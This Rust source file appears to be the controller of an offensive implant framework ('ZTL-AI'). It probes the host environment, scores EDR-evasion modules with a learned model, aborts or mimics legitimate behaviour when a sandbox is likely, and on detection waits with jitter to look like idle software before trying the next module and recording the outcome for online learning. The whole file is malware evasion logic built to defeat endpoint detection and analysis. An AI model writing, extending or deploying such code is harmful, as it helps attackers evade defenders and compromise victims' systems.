//! AI Evasion Controller — replaces the random-variant evasion_controller.rs
//!
//! Execution flow:
//!   1. probe()   — collect 52 environment features
//!   2. decide()  — GBDT inference → 7 decisions
//!   3. execute() — run primary module
//!   4. If DETECTED: wait → re-probe → try fallback → record outcome
//!   5. record()  — update outcome store (online learning)

use crate::features::{self, vector::EnvironmentFeatures};
use crate::ai::{self, decisions::*, feedback::{Outcome, OutcomeRecord, OutcomeStore}};
use std::time::Duration;

/// The main AI controller — create one at startup, call `run()` to execute.
pub struct AIController {
    env:         EnvironmentFeatures,
    decision:    AIDecision,
    outcomes:    OutcomeStore,
    store_key:   [u8; 32],
}

impl AIController {
    /// Initialize: probe environment, run AI inference, load outcome history.
    /// `license_key_bytes`: 32 bytes derived from the operator's license ID.
    pub fn init(license_key_bytes: [u8; 32]) -> Self {
        log::info!("[controller] initialising ZTL-AI...");

        // Step 1: Collect all 52 environment features
        let env = features::collect_all();

        // Step 2: Load outcome history (online learning store)
        let outcomes = OutcomeStore::open(license_key_bytes);

        // Step 3: Run GBDT inference → 7 decisions
        let decision = ai::make_decision(&env, &outcomes);

        log::info!(
            "[controller] ready — sandbox={:?} primary_evasion={}",
            decision.sandbox_response,
            decision.evasion_ranking.first().map(|r| r.0.name()).unwrap_or("none")
        );

        Self { env, decision, outcomes, store_key: license_key_bytes }
    }

    /// Re-probe the environment and re-run inference.
    /// Call this after a module failure — EDR state may have changed.
    pub fn re_probe(&mut self) {
        log::debug!("[controller] re-probing environment...");
        self.env = features::collect_all();
        self.decision = ai::make_decision(&self.env, &self.outcomes);
    }

    /// Get the current AI decision (read-only view).
    pub fn decision(&self) -> &AIDecision {
        &self.decision
    }

    /// Get the current environment snapshot.
    pub fn environment(&self) -> &EnvironmentFeatures {
        &self.env
    }

    /// Execute the AI-selected evasion sequence.
    ///
    /// Tries ranked modules in order. On detection:
    ///   1. Record failure → online learning adjusts future scores
    ///   2. Wait (jittered) — avoids EDR correlation
    ///   3. Re-probe (EDR might have changed state)
    ///   4. Try next ranked module
    ///
    /// Returns Ok(module_used) on first success, Err if all modules exhausted.
    pub async fn execute_evasion_sequence(
        &mut self,
        executor: &impl ModuleExecutor,
    ) -> Result<EvasionModule, AIError> {
        // Gate on sandbox response
        match self.decision.sandbox_response {
            SandboxResponse::SelfDestructClean => {
                log::warn!("[controller] sandbox probability >80% — aborting");
                return Err(AIError::SandboxDetected);
            }
            SandboxResponse::MimicLegitimate => {
                log::warn!("[controller] sandbox probability 55-80% — running mimic-only");
                executor.execute_mimic_mode().await;
                return Err(AIError::SandboxDetected);
            }
            _ => {}
        }

        let modules: Vec<(EvasionModule, f32)> = self.decision.evasion_ranking.clone();
        let env_fp = self.env.fingerprint();

        for (module, detection_prob) in &modules {
            // Safety gate: skip if AI says >abort_threshold risk
            if *detection_prob > self.decision.abort_threshold {
                log::debug!("[controller] {} p={:.2} > abort={:.2}, skipping all remaining",
                    module.name(), detection_prob, self.decision.abort_threshold);
                break;
            }

            log::info!("[controller] trying {} (p_detect={:.2})", module.name(), detection_prob);

            match executor.execute(*module, &self.env).await {
                ExecutionResult::Success => {
                    self.record_outcome(*module, Outcome::Success, env_fp);
                    log::info!("[controller] ✓ {} succeeded", module.name());
                    return Ok(*module);
                }
                ExecutionResult::Detected => {
                    self.record_outcome(*module, Outcome::Detected, env_fp);
                    log::warn!("[controller] ✗ {} DETECTED — waiting and re-probing", module.name());
                    // Wait: jittered sleep (look like app idle, not retry loop)
                    self.wait_and_relearn().await;
                }
                ExecutionResult::Timeout => {
                    self.record_outcome(*module, Outcome::Timeout, env_fp);
                    log::warn!("[controller] ✗ {} timed out", module.name());
                    self.wait_and_relearn().await;
                }
                ExecutionResult::Error(e) => {
                    self.record_outcome(*module, Outcome::Error, env_fp);
                    log::error!("[controller] {} error: {}", module.name(), e);
                    // Don't re-probe on error — it's a code problem, not EDR
                }
            }
        }

        Err(AIError::AllModulesExhausted)
    }

    // ── Private helpers ───────────────────────────────────────────────────────

    fn record_outcome(&mut self, module: EvasionModule, outcome: Outcome, env_fp: u64) {
        let record = OutcomeRecord::new(
            env_fp,
            module as u8,
            0, // module_type: 0 = evasion
            self.env.edr_vendor,
            self.env.os_type,
            outcome,
        );
        self.outcomes.record(record);
    }

    /// Wait with jitter, then re-probe environment.
    /// "If a decision fails — wait, learn about the current system, try next."
    async fn wait_and_relearn(&mut self) {
        use rand::Rng;
        // Random wait: 3–12 seconds. Looks like normal application idle.
        let wait_ms: u64 = rand::thread_rng().gen_range(3_000..12_000);
        log::debug!("[controller] waiting {}ms before re-probe", wait_ms);
        tokio::time::sleep(Duration::from_millis(wait_ms)).await;
        // Re-probe: EDR might have changed state (e.g., scan finished)
        self.re_probe();
    }
}

// ── Traits for executor injection ─────────────────────────────────────────────

/// Result of executing one module
pub enum ExecutionResult {
    Success,
    Detected,
    Timeout,
    Error(String),
}

/// Trait that ZTL-Max implements — maps EvasionModule enum to actual module code
#[async_trait::async_trait]
pub trait ModuleExecutor: Send + Sync {
    async fn execute(&self, module: EvasionModule, env: &EnvironmentFeatures) -> ExecutionResult;
    async fn execute_mimic_mode(&self);
}

// ── Error types ───────────────────────────────────────────────────────────────

#[derive(Debug)]
pub enum AIError {
    SandboxDetected,
    AllModulesExhausted,
}

impl std::fmt::Display for AIError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::SandboxDetected       => write!(f, "sandbox/analysis environment detected"),
            Self::AllModulesExhausted   => write!(f, "all evasion modules exhausted"),
        }
    }
}
